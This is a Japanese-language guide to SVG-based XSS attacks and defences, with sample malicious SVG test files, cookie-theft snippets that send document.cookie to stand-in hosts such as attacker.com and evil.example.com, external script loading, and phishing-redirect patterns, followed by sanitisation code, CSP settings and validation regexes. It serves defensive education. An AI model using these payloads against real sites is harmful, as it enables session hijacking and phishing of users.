# SVG攻撃パターン実装ガイド

このドキュメントでは、SVGファイルを使った様々な攻撃パターンの実装例とその危険性について解説します。

## 目次

1. [基本的なスクリプトインジェクション](#1-基本的なスクリプトインジェクション)
2. [イベントハンドラによる攻撃](#2-イベントハンドラによる攻撃)
3. [Cookie窃取攻撃](#3-cookie窃取攻撃)
4. [外部スクリプトの読み込み](#4-外部スクリプトの読み込み)
5. [フィッシング・リダイレクト攻撃](#5-フィッシングリダイレクト攻撃)

---

## 1. 基本的なスクリプトインジェクション

### 概要
SVG内に`<script>`タグを埋め込むことで、任意のJavaScriptコードを実行できます。これは最も基本的で危険な攻撃パターンです。

### 危険度
🔴 **危険（Critical）**

### 実装例
ファイル: [`test/malicious_alert.svg`](../test/malicious_alert.svg)

```xml
<svg xmlns="http://www.w3.org/2000/svg" width="200" height="200">
  <rect width="200" height="200" fill="#4CAF50"/>
  <text x="100" y="100" text-anchor="middle" fill="white" font-size="20">安全な画像</text>
  <script type="text/javascript">
    <![CDATA[
    // 悪意のあるスクリプト - アラートを表示
    alert('このSVGファイルにはスクリプトが含まれています！XSS攻撃の可能性があります。');
    ]]>
  </script>
</svg>
```

### 攻撃の仕組み
1. ユーザーがSVGファイルを開く
2. ブラウザがSVGをレンダリング
3. `<script>`タグ内のJavaScriptが自動的に実行される
4. alert()が表示される（実際の攻撃では、より悪質なコードが実行される）

### 防御策
- SVGファイルから`<script>`タグを完全に削除（サニタイゼーション）
- Content Security Policy (CSP) で `script-src 'none'` を設定
- SVGを画像として扱い、スクリプト実行を無効化

---

## 2. イベントハンドラによる攻撃

### 概要
`<script>`タグを使わずに、SVG要素のイベントハンドラ属性（onclick, onload等）を悪用してスクリプトを実行します。

### 危険度
🔴 **危険（Critical）**

### 実装例
ファイル: [`test/malicious_onload.svg`](../test/malicious_onload.svg)

```xml
<svg xmlns="http://www.w3.org/2000/svg" width="200" height="200"
     onload="alert('onloadイベントが実行されました！')">
  <circle cx="100" cy="100" r="80" fill="#2196F3"/>
  <text x="100" y="110" text-anchor="middle" fill="white" font-size="16">
    クリックしてください
  </text>
  <rect x="50" y="150" width="100" height="30" fill="#FF5722"
        onclick="alert('onclickイベント！このSVGは悪意があります。')"/>
  <text x="100" y="170" text-anchor="middle" fill="white" font-size="12">
    ボタン
  </text>
</svg>
```

### 主要なイベントハンドラ
- `onload` - SVG読み込み時に自動実行（最も危険）
- `onclick` - クリック時に実行
- `onmouseover` - マウスオーバー時に実行
- `onfocus` - フォーカス時に実行
- `onerror` - エラー発生時に実行

### 攻撃の仕組み
1. SVGファイルを開くだけで`onload`が実行される（ユーザー操作不要）
2. ユーザーがSVG要素をクリックすると`onclick`が実行される
3. `<script>`タグのフィルタリングをバイパスできる

### 防御策
- すべての`on*`属性を削除
- DOMPurifyなどのライブラリで属性を厳格にフィルタリング
- 許可リストベースのバリデーション

---

## 3. Cookie窃取攻撃

### 概要
`document.cookie`にアクセスして、ユーザーのセッション情報を盗み出します。盗んだCookieを外部サーバーに送信することで、セッションハイジャックが可能になります。

### 危険度
🔴 **危険（Critical）**

### 実装例
ファイル: [`test/malicious_cookie_stealer.svg`](../test/malicious_cookie_stealer.svg)

```xml
<svg xmlns="http://www.w3.org/2000/svg" width="300" height="200">
  <rect width="300" height="200" fill="#FF9800"/>
  <text x="150" y="100" text-anchor="middle" fill="white" font-size="18">
    重要な通知
  </text>
  <script type="text/javascript">
    <![CDATA[
    // Cookie盗み出しの疑似コード
    var cookies = document.cookie;
    console.log('Stolen cookies:', cookies);

    // 外部サーバーへの送信を試みる（デモ用にコメントアウト）
    // fetch('https://evil.example.com/steal?data=' + encodeURIComponent(cookies));

    // ユーザーを騙すためのアラート
    alert('セキュリティ更新が必要です。Cookie情報: ' + cookies);
    ]]>
  </script>
</svg>
```

### 攻撃の仕組み
1. SVGが読み込まれると、スクリプトが実行される
2. `document.cookie`でCookie情報を取得
3. `fetch()`や`XMLHttpRequest`で攻撃者のサーバーに送信
4. 攻撃者は盗んだCookieを使ってユーザーになりすます

### 実際の攻撃例
```javascript
// 実際の攻撃では、このようなコードが使われる
var stolen = document.cookie;
var img = new Image();
img.src = 'https://attacker.com/steal?c=' + encodeURIComponent(stolen);
```

### 防御策
- HttpOnly属性をCookieに設定（JavaScriptからアクセス不可に）
- SameSite属性を設定してCSRF対策
- CSPで外部ドメインへの通信を制限

---

## 4. 外部スクリプトの読み込み

### 概要
SVGから外部のJavaScriptファイルや画像を読み込むことで、より高度な攻撃や追跡が可能になります。

### 危険度
🔴 **危険（Critical）**

### 実装例
ファイル: [`test/malicious_external_script.svg`](../test/malicious_external_script.svg)

```xml
<svg xmlns="http://www.w3.org/2000/svg"
     xmlns:xlink="http://www.w3.org/1999/xlink"
     width="200" height="200">
  <rect width="200" height="200" fill="#9C27B0"/>
  <text x="100" y="100" text-anchor="middle" fill="white" font-size="16">
    外部スクリプト読み込み
  </text>

  <!-- 外部スクリプトの参照（実際には存在しないURL） -->
  <script type="text/javascript" xlink:href="https://evil.example.com/malicious.js"/>

  <!-- 外部画像の参照（トラッキングピクセル） -->
  <image xlink:href="https://evil.example.com/tracking-pixel.png"
         width="1" height="1"/>

  <script type="text/javascript">
    <![CDATA[
    console.log('外部リソースを読み込もうとしています');
    ]]>
  </script>
</svg>
```

### 攻撃の仕組み
1. **外部スクリプト**: より複雑な攻撃コードを外部から読み込む
2. **トラッキングピクセル**: 1x1の透明画像でユーザーを追跡
3. **外部フォント**: WebフォントのURLで情報漏洩

### トラッキングの例
```xml
<!-- ユーザーがSVGを開くだけで、攻撃者のサーバーにリクエストが送信される -->
<image xlink:href="https://tracker.com/log?user=victim&time=2024-01-01"
       width="0" height="0"/>
```

### 防御策
- すべての外部参照（`xlink:href`, `href`, `src`）を無効化
- CSPで外部ドメインへのリソース読み込みを制限
- `img-src 'self'` で同一オリジンのみ許可

---

## 5. フィッシング・リダイレクト攻撃

### 概要
ユーザーを悪意のあるサイトに自動的にリダイレクトします。フィッシングサイトやマルウェア配布サイトへの誘導に使われます。

### 危険度
🔴 **危険（Critical）**

### 実装例
ファイル: [`test/malicious_redirection.svg`](../test/malicious_redirection.svg)

```xml
<svg xmlns="http://www.w3.org/2000/svg" width="250" height="150">
  <rect width="250" height="150" fill="#E91E63"/>
  <text x="125" y="75" text-anchor="middle" fill="white" font-size="14">
    プレゼントが当たりました！
  </text>

  <script type="text/javascript">
    <![CDATA[
    // フィッシングサイトへの自動リダイレクト（デモ用にコメントアウト）
    // setTimeout(function() {
    //   window.location.href = 'https://phishing-site.example.com';
    // }, 3000);

    // 代わりにアラートを表示
    setTimeout(function() {
      alert('3秒後に悪意のあるサイトにリダイレクトされるところでした！');
    }, 3000);

    console.log('悪意のあるリダイレクトスクリプトが実行されました');
    ]]>
  </script>
</svg>
```

### 攻撃パターン

#### パターン1: 即座にリダイレクト
```javascript
window.location.href = 'https://phishing-site.com';
```

#### パターン2: 遅延リダイレクト（検出を回避）
```javascript
setTimeout(function() {
  window.location.href = 'https://phishing-site.com';
}, 5000); // 5秒後
```

#### パターン3: ユーザー操作を偽装
```javascript
// クリックイベントに偽装して検出を回避
document.addEventListener('click', function() {
  window.location.href = 'https://phishing-site.com';
}, { once: true });
```

### 攻撃の仕組み
1. 魅力的なメッセージでユーザーを騙す（「プレゼント」「重要な通知」等）
2. SVGを開くと、スクリプトが実行される
3. 数秒後に悪意のあるサイトへ自動リダイレクト
4. フィッシングサイトで認証情報を盗む、またはマルウェアをダウンロードさせる

### 防御策
- `window.location`へのアクセスを制限
- CSPで`navigate-to`ディレクティブを使用
- サンドボックス環境で実行（`sandbox`属性）

---

## SVG表示方法によるセキュリティの違い

### 危険度比較表

| 表示方法 | スクリプト実行 | インタラクティブ性 | 危険度 | 推奨度 |
|---------|------------|---------------|-------|--------|
| `<img src="file.svg">` | ❌ なし | ❌ なし | 🟢 安全 | ✅ 推奨 |
| `background-image: url()` | ❌ なし | ❌ なし | 🟢 安全 | ✅ 推奨 |
| `<object data="file.svg">` | ✅ **実行される** | ✅ あり | 🔴 危険 | ❌ 避ける |
| `<iframe src="file.svg">` | ✅ **実行される** | ✅ あり | 🔴 危険 | ⚠️ sandboxなら可 |
| `<embed src="file.svg">` | ✅ **実行される** | ✅ あり | 🔴 危険 | ❌ 避ける |
| `dangerouslySetInnerHTML` | ❌ なし | ⚠️ 条件付き | 🟡 注意 | ⚠️ 要検証 |
| `innerHTML` | ❌ なし | ⚠️ 条件付き | 🟡 注意 | ⚠️ 要検証 |

### 安全な実装例

#### ✅ 推奨: imgタグで表示

```html
<!-- スクリプトは実行されない -->
<img src="/uploads/user-avatar.svg" alt="User Avatar">
```

```jsx
// React
function SafeSvgDisplay({ svgUrl }) {
  return <img src={svgUrl} alt="SVG" />;
}
```

**利点:**
- スクリプトが実行されない
- シンプルで安全
- パフォーマンスが良い

**欠点:**
- SVG内のリンクやアニメーションが動作しない
- CSSの`:hover`などが効かない

#### ✅ 推奨: CSS background-image

```css
.avatar {
  background-image: url('/uploads/user-avatar.svg');
  background-size: cover;
}
```

**利点:**
- スクリプトが実行されない
- レスポンシブ対応が容易

#### ⚠️ 条件付き推奨: サニタイズ後のインライン埋め込み

```javascript
import DOMPurify from 'dompurify';

// サニタイズしてから表示
function SafeInlineSvg({ svgContent }) {
  const cleanSvg = DOMPurify.sanitize(svgContent, {
    USE_PROFILES: { svg: true, svgFilters: true }
  });

  return <div dangerouslySetInnerHTML={{ __html: cleanSvg }} />;
}
```

**利点:**
- インタラクティブなSVGが使える
- スタイリングの柔軟性が高い

**注意点:**
- 必ずサニタイズライブラリを使用
- 定期的にライブラリを更新

### 危険な実装例

#### ❌ 危険: objectタグで直接表示

```html
<!-- スクリプトが実行される！ -->
<object data="/uploads/user-avatar.svg" type="image/svg+xml"></object>
```

**なぜ危険か:**
- SVG内の`<script>`タグが実行される
- イベントハンドラ（onclick等）が動作する
- 外部スクリプトの読み込みが可能
- ユーザーのCookieやローカルストレージにアクセス可能

**攻撃シナリオ:**
```xml
<!-- 攻撃者がアップロードするSVG -->
<svg xmlns="http://www.w3.org/2000/svg">
  <script>
    // ユーザーのセッションCookieを盗む
    fetch('https://attacker.com/steal', {
      method: 'POST',
      body: document.cookie
    });
  </script>
</svg>
```

#### ❌ 危険: embedタグで表示

```html
<!-- スクリプトが実行される！ -->
<embed src="/uploads/user-avatar.svg" type="image/svg+xml">
```

同じく危険。レガシーなタグで、objectと同様の問題がある。

#### ⚠️ 条件付き: iframeで表示

```html
<!-- sandboxなしは危険 -->
<iframe src="/uploads/user-avatar.svg"></iframe>

<!-- sandboxありなら比較的安全 -->
<iframe src="/uploads/user-avatar.svg" sandbox></iframe>

<!-- スクリプトを許可したい場合（注意が必要） -->
<iframe src="/uploads/user-avatar.svg" sandbox="allow-scripts"></iframe>
```

**sandbox属性の効果:**
- `sandbox` - すべてのスクリプト実行を禁止
- `sandbox="allow-scripts"` - スクリプトは実行されるが、同一オリジンでは実行されない
- `sandbox="allow-scripts allow-same-origin"` - 危険！objectと同等

### 実装ケーススタディ

#### ケース1: ユーザーアバター画像

```typescript
// ❌ 悪い例
function UserAvatar({ userId }) {
  const avatarUrl = `/api/users/${userId}/avatar.svg`;
  return <object data={avatarUrl} type="image/svg+xml" />;
}

// ✅ 良い例
function UserAvatar({ userId }) {
  const avatarUrl = `/api/users/${userId}/avatar.svg`;
  return <img src={avatarUrl} alt="User Avatar" />;
}
```

#### ケース2: アイコンライブラリ

```typescript
// ❌ 悪い例 - 外部SVGを直接読み込む
function Icon({ name }) {
  return <object data={`/icons/${name}.svg`} />;
}

// ✅ 良い例1 - imgタグを使用
function Icon({ name }) {
  return <img src={`/icons/${name}.svg`} alt={name} />;
}

// ✅ 良い例2 - React Componentとして管理
import { ReactComponent as IconName } from './icons/icon-name.svg';
function Icon() {
  return <IconName />;
}

// ✅ 良い例3 - インライン化（ビルド時）
import iconSvg from './icon.svg?inline';
function Icon() {
  return <div dangerouslySetInnerHTML={{ __html: iconSvg }} />;
}
```

#### ケース3: ユーザー生成コンテンツ

```typescript
// ❌ 最悪の例
function UserUploadedSvg({ svgContent }) {
  // 生のSVGを直接表示 - XSS脆弱性！
  return <div dangerouslySetInnerHTML={{ __html: svgContent }} />;
}

// ⚠️ まだ危険
function UserUploadedSvg({ svgUrl }) {
  // URLから読み込むが、objectタグは危険
  return <object data={svgUrl} type="image/svg+xml" />;
}

// ✅ 安全な例1 - imgタグで表示
function UserUploadedSvg({ svgUrl }) {
  return <img src={svgUrl} alt="User uploaded SVG" />;
}

// ✅ 安全な例2 - サーバー側でサニタイズ
async function sanitizeSvgOnServer(svgContent: string) {
  const DOMPurify = require('isomorphic-dompurify');
  return DOMPurify.sanitize(svgContent, {
    USE_PROFILES: { svg: true }
  });
}

function UserUploadedSvg({ svgUrl }) {
  const [safeSvg, setSafeSvg] = useState('');

  useEffect(() => {
    fetch(`/api/sanitize-svg?url=${encodeURIComponent(svgUrl)}`)
      .then(r => r.text())
      .then(setSafeSvg);
  }, [svgUrl]);

  return <div dangerouslySetInnerHTML={{ __html: safeSvg }} />;
}
```

#### ケース4: SVGエディター（意図的にスクリプトを実行したい場合）

```typescript
// スクリプト実行が必要な場合（慎重に！）
function SvgPreview({ svgContent }) {
  const [showPreview, setShowPreview] = useState(false);
  const blobUrl = useMemo(() => {
    const blob = new Blob([svgContent], { type: 'image/svg+xml' });
    return URL.createObjectURL(blob);
  }, [svgContent]);

  return (
    <div>
      {/* 警告を表示 */}
      {!showPreview && (
        <div className="warning">
          <p>⚠️ このSVGにはスクリプトが含まれています</p>
          <button onClick={() => setShowPreview(true)}>
            危険を承知でプレビュー
          </button>
        </div>
      )}

      {/* sandboxで隔離 */}
      {showPreview && (
        <iframe
          src={blobUrl}
          sandbox="allow-scripts"
          style={{ border: 'none' }}
        />
      )}
    </div>
  );
}
```

### フレームワーク別の実装

#### Next.js

```typescript
// next.config.js
module.exports = {
  webpack(config) {
    config.module.rules.push({
      test: /\.svg$/,
      use: ['@svgr/webpack']  // SVGをReact Componentに変換
    });
    return config;
  }
};

// 使用例
import Logo from './logo.svg';
function Header() {
  return <Logo />;  // 安全
}
```

#### Vue.js

```vue
<!-- ✅ 安全 -->
<template>
  <img :src="svgUrl" alt="SVG">
</template>

<!-- ❌ 危険 -->
<template>
  <object :data="svgUrl" type="image/svg+xml"></object>
</template>
```

#### Angular

```typescript
// ✅ 安全
@Component({
  template: '<img [src]="svgUrl" alt="SVG">'
})
export class SafeSvgComponent {
  svgUrl = '/path/to/image.svg';
}

// ⚠️ 要サニタイズ
import { DomSanitizer } from '@angular/platform-browser';

@Component({
  template: '<div [innerHTML]="safeSvg"></div>'
})
export class SafeSvgComponent {
  safeSvg;

  constructor(private sanitizer: DomSanitizer) {
    // Angularの組み込みサニタイザーを使用
    this.safeSvg = this.sanitizer.sanitize(
      SecurityContext.HTML,
      svgContent
    );
  }
}
```

### チェックリスト

実装時に確認すべき項目：

- [ ] ユーザーがアップロードしたSVGを`<img>`タグで表示している
- [ ] `<object>`, `<embed>`, `<iframe>`（sandboxなし）を使用していない
- [ ] SVGを直接DOMに挿入する場合、必ずサニタイズしている
- [ ] サニタイズライブラリ（DOMPurify等）を使用している
- [ ] Content Security Policy (CSP) を設定している
- [ ] サーバー側でSVGの検証を行っている
- [ ] ファイルアップロード時に危険なタグをチェックしている
- [ ] アップロードされたファイルを別ドメインで配信している（可能であれば）

### よくある質問

**Q: SVG内のアニメーション（SMIL）を動かしたいが、安全に実装できる？**

A: `<img>`タグでもSMILアニメーションは動作します。スクリプトを使わないアニメーションなら安全です。

```xml
<!-- これは<img>タグでも動作し、安全 -->
<svg xmlns="http://www.w3.org/2000/svg">
  <circle cx="50" cy="50" r="20">
    <animate attributeName="r" from="20" to="40" dur="1s" repeatCount="indefinite"/>
  </circle>
</svg>
```

**Q: SVG内のリンク（`<a>`タグ）を有効にしたい**

A: `<img>`タグでは無効です。リンクを有効にする場合は、サニタイズしてから`dangerouslySetInnerHTML`で埋め込むか、信頼できるSVGのみ使用してください。

**Q: ユーザーにインタラクティブなSVGをアップロードさせたい**

A: セキュリティリスクが高いため、以下の対策を**すべて**実施してください：
1. 厳格なサニタイゼーション
2. CSPの設定
3. 別ドメインでの配信
4. サンドボックス化されたiframeでの表示
5. ユーザーへの警告表示

## 総合的な防御策

### 1. Content Security Policy (CSP)

```http
Content-Security-Policy:
  default-src 'self';
  script-src 'none';
  img-src 'self';
  style-src 'self' 'unsafe-inline';
  object-src 'none';
  frame-ancestors 'none';
```

### 2. SVGサニタイゼーション

```javascript
// 危険な要素・属性を削除
const dangerousElements = ['script', 'iframe', 'object', 'embed'];
const dangerousAttributes = /^on\w+/; // onclick, onload等

function sanitizeSVG(svgString) {
  const parser = new DOMParser();
  const doc = parser.parseFromString(svgString, 'image/svg+xml');

  // 危険な要素を削除
  dangerousElements.forEach(tag => {
    const elements = doc.querySelectorAll(tag);
    elements.forEach(el => el.remove());
  });

  // 危険な属性を削除
  const allElements = doc.querySelectorAll('*');
  allElements.forEach(el => {
    Array.from(el.attributes).forEach(attr => {
      if (dangerousAttributes.test(attr.name)) {
        el.removeAttribute(attr.name);
      }
      if (attr.value.startsWith('javascript:')) {
        el.removeAttribute(attr.name);
      }
    });
  });

  return new XMLSerializer().serializeToString(doc);
}
```

### 3. 適切なContent-Type設定

```http
# SVGをテキストとして配信（スクリプト実行を無効化）
Content-Type: text/plain
Content-Disposition: attachment; filename="image.svg"
```

### 4. サンドボックス化

```html
<!-- iframeで隔離してスクリプトを無効化 -->
<iframe src="image.svg" sandbox></iframe>

<!-- スクリプト実行を許可する場合（注意が必要） -->
<iframe src="image.svg" sandbox="allow-scripts"></iframe>
```

### 5. 入力検証

```javascript
// アップロード時に検証
function validateSVG(file) {
  return new Promise((resolve, reject) => {
    const reader = new FileReader();
    reader.onload = (e) => {
      const content = e.target.result;

      // 危険なパターンをチェック
      if (/<script/i.test(content)) {
        reject('SVGにスクリプトタグが含まれています');
      }
      if (/on\w+\s*=/i.test(content)) {
        reject('SVGにイベントハンドラが含まれています');
      }
      if (/javascript:/i.test(content)) {
        reject('SVGにjavascript:スキームが含まれています');
      }

      resolve(content);
    };
    reader.readAsText(file);
  });
}
```

---

## まとめ

SVGファイルは一見安全な画像ファイルに見えますが、実際にはJavaScriptを実行できる強力な機能を持っています。適切なセキュリティ対策なしにユーザー生成のSVGを扱うと、深刻なXSS攻撃の脆弱性となります。

### 重要なポイント

1. **ユーザー生成SVGを信頼しない**
2. **多層防御を実装する**（CSP + サニタイゼーション + バリデーション）
3. **最小権限の原則**を適用（必要最小限の機能のみ許可）
4. **定期的にセキュリティテストを実施**

### 参考リンク

- [OWASP XSS Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
- [Content Security Policy Reference](https://content-security-policy.com/)
- [SVG Security Overview](https://www.w3.org/TR/SVG/security.html)
- [DOMPurify Library](https://github.com/cure53/DOMPurify)

---

**⚠️ 免責事項**: このドキュメントの内容は教育目的のみです。悪意のある目的で使用することは法律で禁止されています。
